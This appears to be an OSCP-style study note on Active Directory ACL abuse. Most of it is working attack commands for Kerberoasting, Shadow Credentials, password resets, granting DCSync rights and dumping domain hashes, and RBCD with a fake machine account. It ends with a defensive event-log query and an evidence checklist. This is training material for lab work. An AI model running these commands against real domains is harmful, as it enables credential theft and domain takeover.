---
title: Active Directory identity and ACL abuse
description: Turn directory permissions and identity data into validated account transitions
tags:
  - oscp
  - techniques
  - active-directory
  - acl
  - identity
  - netexec
  - bloodhound
  - impacket
---

# Active Directory identity and ACL abuse

> **Tool choice.** NetExec is the first choice for SMB/LDAP inventory. Use BloodHound and directory-specific tools for relationship and ACL analysis, with manual LDAP queries as fallback.

## Core model

Treat every BloodHound edge as a hypothesis. The useful chain is:

```text
NXC quick reference: nxc ldap --help
source principal → exact right → destination object → required condition → next identity/access
```

Record domain, DC, DNS, clock difference, account format, authentication type, and the service used to validate each transition.

## Workflow

1. Collect users, groups, computers, SPNs, trusts, shares, sessions, delegation, certificate templates, and object ACLs.
2. Build an identity ledger: material, source, validated service, effective rights, and next test.
3. Recheck important edges with current directory data. Confirm inheritance, object type, required privileges, and whether the destination is reachable.
4. After every transition, enumerate again as the new identity. Group membership, remote logon rights, shares, and object permissions may change.
5. Avoid broad password guessing; read policy and prefer discovered clues, offline cracking, or narrowly justified tests.

## CLI — enumeration & collection

> **Placeholders used throughout:** `DOMAIN` = `domain.local`, `DC` = DC hostname/IP, `attacker` / `PASS` = your controlled creds, `victim` = the target principal. Swap `-p PASS` for `-H <nthash>` to pass-the-hash.

**NetExec — SMB/LDAP inventory**

```bash
nxc smb DC -u attacker -p PASS --users --groups --shares --sessions --loggedon-users
nxc ldap DC -u attacker -p PASS --bloodhound -c All --dns-server DC   # BloodHound collection over LDAP
nxc ldap DC -u attacker -p PASS --kerberoasting kerb.txt              # SPN accounts → TGS hashes
nxc ldap DC -u attacker -p PASS --asreproast asrep.txt               # no-preauth accounts
nxc ldap DC -u attacker -p PASS --trusted-for-delegation --admin-count
nxc ldap DC -u attacker -p PASS -M maq                                # ms-DS-MachineAccountQuota (RBCD prep)
```

**BloodHound collectors**

```bash
# Linux (remote)
bloodhound-python -u attacker -p PASS -d DOMAIN -dc DC -ns <DC-ip> -c All
```

```powershell
# Windows (on-host)
SharpHound.exe -c All --zipfilename loot
```

**Impacket — targeted identity collection**

```bash
GetADUsers.py -all DOMAIN/attacker:PASS -dc-ip DC
GetUserSPNs.py DOMAIN/attacker:PASS -dc-ip DC -request          # Kerberoast
GetNPUsers.py DOMAIN/ -usersfile users.txt -dc-ip DC -no-pass   # AS-REP roast
findDelegation.py DOMAIN/attacker:PASS -dc-ip DC                # unconstrained / constrained / RBCD
```

**Manual LDAP (fallback)**

```bash
ldapsearch -x -H ldap://DC -D "attacker@DOMAIN" -w PASS -b "dc=domain,dc=local" "(objectClass=user)" sAMAccountName memberOf
```

## Reusable ACL patterns

| Right or condition                                     | Technique direction                                                                                                |
|--------------------------------------------------------|--------------------------------------------------------------------------------------------------------------------|
| `GenericWrite` on a user/computer                      | Shadow Credentials, attribute modification, or other account-specific abuse; confirm the target and rollback state |
| `AddSelf` to a group                                   | Add the source account, then re-enumerate rights inherited from the group                                          |
| `ForceChangePassword` / password write                 | Reset only when authorized; validate the destination account and logon path                                        |
| Write access to Deleted Objects or a tombstone         | Reanimate the object, then validate its password and enabled state                                                 |
| Create-child plus a writable service account/dMSA path | Confirm domain/server prerequisites before any delegated-account technique                                         |
| Machine account or DNS record write                    | Consider relay, RBCD, or name-resolution redirection only after proving the exact rights                           |

Use [[OSCP/06-Active-Directory/01-AD-Enumeration|AD enumeration]] and [[OSCP/Reference/Active-Directory|AD command reference]] for collection and syntax.

## ACL abuse — commands by right

### `GenericWrite` / `GenericAll` on a **user** → Shadow Credentials (preferred, no password reset)

Writes `msDS-KeyCredentialLink`, then PKINIT for a TGT / NT hash. Needs a 2016+ DC with PKINIT (ADCS not required).

```bash
# Linux — one-shot (add key, auth, dump NT hash, clean up)
certipy-ad shadow auto -u attacker@DOMAIN -p PASS -account victim
# Linux — manual
pywhisker.py -d DOMAIN -u attacker -p PASS --target victim --action add
gettgtpkinit.py -cert-pfx victim.pfx -pfx-pass '' DOMAIN/victim victim.ccache
```

```powershell
# Windows
Whisker.exe add /target:victim
Rubeus.exe asktgt /user:victim /certificate:cert.pfx /password:PFXPASS /getcredentials /nowrap
```

### `GenericWrite` / `GenericAll` on a user → Targeted Kerberoast (set SPN → roast → clear)

Quieter than a password reset when you only need a crackable hash.

```bash
targetedKerberoast.py -d DOMAIN -u attacker -p PASS --dc-host DC
```

```powershell
Set-DomainObject -Identity victim -Set @{serviceprincipalname='fake/SPN'}
Get-DomainSPNTicket -Identity victim | fl
Set-DomainObject -Identity victim -Clear serviceprincipalname
```

### `ForceChangePassword` / password write → reset the target

```bash
net rpc password victim 'NewP@ssw0rd1' -U 'DOMAIN/attacker%PASS' -S DC
bloodyAD --host DC -d DOMAIN -u attacker -p PASS set password victim 'NewP@ssw0rd1'
rpcclient -U 'DOMAIN/attacker%PASS' DC -c 'setuserinfo2 victim 23 NewP@ssw0rd1'
```

```powershell
Set-DomainUserPassword -Identity victim -AccountPassword (ConvertTo-SecureString 'NewP@ssw0rd1' -AsPlainText -Force)
```

### `AddSelf` / `AddMember` / `WriteMember` on a **group** → join it

```bash
bloodyAD --host DC -d DOMAIN -u attacker -p PASS add groupMember 'IT_SUPPORT' attacker
net rpc group addmem 'IT_SUPPORT' attacker -U 'DOMAIN/attacker%PASS' -S DC
```

```powershell
Add-DomainGroupMember -Identity 'IT_SUPPORT' -Members attacker
```

Then **re-enumerate** — the inherited rights are the point.

### `WriteDACL` / `WriteOwner` on the **domain** (or a user) → grant yourself DCSync

```bash
owneredit.py -action write -new-owner attacker -target victim 'DOMAIN/attacker:PASS'
dacledit.py -action write -rights DCSync -principal attacker -target-dn 'DC=domain,DC=local' 'DOMAIN/attacker:PASS'
# then:
secretsdump.py -just-dc DOMAIN/attacker:PASS@DC
```

```powershell
Add-DomainObjectAcl -TargetIdentity 'DC=domain,DC=local' -PrincipalIdentity attacker -Rights DCSync
```

→ see [[OSCP/06-Active-Directory/12-DCSync|DCSync]].

### Write to Deleted Objects / tombstone → reanimate

```powershell
Get-ADObject -Filter 'isDeleted -eq $true -and Name -like "*victim*"' -IncludeDeletedObjects
Restore-ADObject -Identity <objectGUID>
```

Validate the restored account's password and enabled state before relying on it.

### Machine-account write / `MachineAccountQuota > 0` → RBCD

```bash
addcomputer.py -computer-name 'EVIL$' -computer-pass 'Comp123!' -dc-ip DC 'DOMAIN/attacker:PASS'
rbcd.py -delegate-from 'EVIL$' -delegate-to 'TARGET$' -action write 'DOMAIN/attacker:PASS'
getST.py -spn 'cifs/target.domain.local' -impersonate Administrator -dc-ip DC 'DOMAIN/EVIL$:Comp123!'
```

```powershell
New-MachineAccount -MachineAccount EVIL -Password (ConvertTo-SecureString 'Comp123!' -AsPlainText -Force)   # PowerMad
Set-ADComputer TARGET -PrincipalsAllowedToDelegateToAccount EVIL$
```

Then pass-the-ticket the resulting `.ccache` (`export KRB5CCNAME=...`).

### DNS record write (ADIDNS) → name-resolution redirection

```bash
dnstool.py -u 'DOMAIN\attacker' -p PASS -a add -r evil.domain.local -d <attacker-ip> DC   # krbrelayx
```

## HTB examples

- [[Writeups/HTB-Machines/Logging-Writeup|Logging]]: `GenericWrite` on `msa_health$` enabled Shadow Credentials; Protected Users forced Kerberos instead of NTLM.
- [[Writeups/HTB-Machines/NanoCorp-Writeup|NanoCorp]]: `AddSelf` to `IT_SUPPORT` combined with `ForceChangePassword` on `monitoring_svc`.
- [[Writeups/HTB-Machines/Checkpoint-Writeup|Checkpoint]]: write access to Deleted Objects reanimated a user, then a known password was tested narrowly against the restored account.
- [[Writeups/HTB-Machines/Pirate-Writeup|Pirate]]: machine-account and delegation rights were chained into access to another host.

## CLI — review directory permission changes

Open Windows PowerShell in the folder containing an exported domain controller Security log named `DC-Security.evtx`. This query selects changes to the security descriptor, which includes the owner and access control lists.

```powershell
$log = (Resolve-Path -LiteralPath '.\DC-Security.evtx' -ErrorAction Stop).Path
$query = "*[System[EventID=5136] and EventData[Data[@Name='AttributeLDAPDisplayName']='nTSecurityDescriptor']]"
Get-WinEvent -Path $log -FilterXPath $query -MaxEvents 20 |
    Format-List TimeCreated, MachineName, RecordId, Message
```

In [event 5136](https://learn.microsoft.com/en-us/windows/security/threat-protection/auditing/event-5136), compare the subject account, object DN and operation type. Use the correlation ID to pair deleted and added values where available. A descriptor change can affect ownership or auditing, so confirm which rights changed before reporting new access. Missing records can reflect the audit configuration or export window.

## Evidence checklist

- [ ] Source identity and authentication method.
- [ ] Exact right and target distinguished name.
- [ ] Required group, privilege, protocol, clock, or signing condition.
- [ ] Resulting identity or ticket validated on a specific service.
- [ ] Original attribute/ACL state recorded for cleanup.
